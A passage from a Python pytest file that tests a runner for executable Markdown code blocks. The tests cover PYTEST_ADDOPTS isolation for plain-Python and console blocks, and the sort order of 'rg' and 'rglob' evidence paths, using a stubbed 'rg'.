    run_python_codeblock(ok_blk, _REPO_ROOT, pytest_config=request.config)
    with pytest.raises(CodeBlockError, match="Plain python pytest block failed"):
        run_python_codeblock(nondet_blk, _REPO_ROOT, pytest_config=request.config)
    with pytest.raises(CodeBlockError, match=r"wrote no \.ambr snapshot"):
        run_python_codeblock(unused_blk, _REPO_ROOT, pytest_config=request.config)


def test_python_pytest_runner_ignores_outer_pytest_addopts(
    tmp_path: pathlib.Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Exported ``PYTEST_ADDOPTS`` does not leak into plain-Python pytest runs."""
    monkeypatch.setenv("PYTEST_ADDOPTS", "-m documentation")

    py_doc = tmp_path / "docs" / "py_addopts.md"
    py_doc.parent.mkdir(parents=True)
    py_doc.write_text(
        (
            "```python\n"
            "def test_runs() -> None:\n"
            "    assert 1 + 1 == 2\n"
            "```\n\n"
            "```python\n"
            "def test_fails() -> None:\n"
            "    assert 1 + 1 == 3\n"
            "```\n"
        ),
        encoding="utf-8",
    )
    py_ok, py_fail = parse_markdown_blocks(py_doc, tmp_path)
    run_python_codeblock(py_ok, _REPO_ROOT)
    with pytest.raises(CodeBlockError, match=r"exit 1"):
        run_python_codeblock(py_fail, _REPO_ROOT)

    sandbox_env = _make_sandbox_env(tmp_path / "sb")
    assert "PYTEST_ADDOPTS" not in sandbox_env


def test_console_pytest_runner_ignores_outer_pytest_addopts(
    tmp_path: pathlib.Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Exported ``PYTEST_ADDOPTS`` does not leak into console pytest commands."""
    monkeypatch.setenv("PYTEST_ADDOPTS", "-m documentation")

    mini_repo = tmp_path / "mini_repo"
    (mini_repo / "tests").mkdir(parents=True)
    (mini_repo / "pyproject.toml").write_text(
        (
            "[tool.pytest.ini_options]\n"
            'asyncio_default_fixture_loop_scope = "function"\n'
            'markers = ["documentation: executable Markdown code-block checks"]\n'
        ),
        encoding="utf-8",
    )
    (mini_repo / "tests" / "test_ok.py").write_text(
        "def test_ok() -> None:\n    assert True\n",
        encoding="utf-8",
    )
    (mini_repo / "tests" / "test_fail.py").write_text(
        "def test_fail() -> None:\n    assert False\n",
        encoding="utf-8",
    )
    console_doc = mini_repo / "docs" / "console_addopts.md"
    console_doc.parent.mkdir(parents=True)
    console_doc.write_text(
        (
            "```console\n"
            "$ uv run pytest tests/test_ok.py\n"
            "```\n\n"
            "```console\n"
            "$ uv run pytest tests/test_fail.py\n"
            "```\n"
        ),
        encoding="utf-8",
    )
    con_ok, con_fail = parse_markdown_blocks(console_doc, mini_repo)
    run_console_codeblock(con_ok, mini_repo)
    with pytest.raises(CodeBlockError, match=r"exit 1"):
        run_console_codeblock(con_fail, mini_repo)


def test_fire_evidence_sorts_rg_and_rglob_posix_paths_identically(
    tmp_path: pathlib.Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Both ``rg`` and ``rglob`` FIRE evidence paths sort by POSIX path order."""
    real_sb = tmp_path / "real_sb"
    rel_paths = (
        ("fire-evidence-01", "a-b", "fire.json"),
        ("fire-evidence-01", "a", "b", "fire.json"),
        ("fire-evidence-01", "case-a", "fire.json"),
        ("fire-evidence-01", "case-b", "fire.json"),
    )
    for parts in rel_paths:
        report = real_sb.joinpath(*parts)
        report.parent.mkdir(parents=True, exist_ok=True)
        report.write_text('{"ok": true}\n', encoding="utf-8")

    expected = (
        "fire-evidence-01/a-b/fire.json",
        "fire-evidence-01/a/b/fire.json",
        "fire-evidence-01/case-a/fire.json",
        "fire-evidence-01/case-b/fire.json",
    )
    cmd = ConsoleCommand(
        command="rg --files --hidden --no-ignore --glob fire.json fire-evidence-01",
        expected_output=expected,
    )
    bad_cmd = ConsoleCommand(
        command=cmd.command,
        expected_output=expected[:-1],
    )

    # Cross-platform stub rg emitting unsorted paths with native OS separators.
    emit_script = (
        "import os; "
        "rows = ["
        "os.path.join('fire-evidence-01', 'case-b', 'fire.json'), "
        "os.path.join('fire-evidence-01', 'a', 'b', 'fire.json'), "
        "os.path.join('fire-evidence-01', 'case-a', 'fire.json'), "
        "os.path.join('fire-evidence-01', 'a-b', 'fire.json')"
        "]; "
        "print('\\n'.join(rows))"
    )
    stub_tokens = ["rg", "-c", emit_script]
    monkeypatch.setattr(shutil, "which", lambda _name: sys.executable)
    _run_fire_evidence_command(cmd, stub_tokens, real_sb, dict(os.environ), "test:1")
    with pytest.raises(CodeBlockError, match="Console output mismatch"):
        _run_fire_evidence_command(
            bad_cmd, stub_tokens, real_sb, dict(os.environ), "test:1"
        )

    # Fallback branch without rg must match the exact same POSIX sort order.
    fallback_tokens = [
        "rg",
        "--files",
        "--hidden",
        "--no-ignore",
        "--glob",
        "fire.json",
        "fire-evidence-01",
    ]
    monkeypatch.setattr(shutil, "which", lambda _name: None)
    _run_fire_evidence_command(
        cmd,
        fallback_tokens,
        real_sb,
        dict(os.environ),
        "test:1",
    )
    with pytest.raises(CodeBlockError, match="Console output mismatch"):
        _run_fire_evidence_command(
            bad_cmd,
            fallback_tokens,
            real_sb,
            dict(os.environ),
            "test:1",
        )
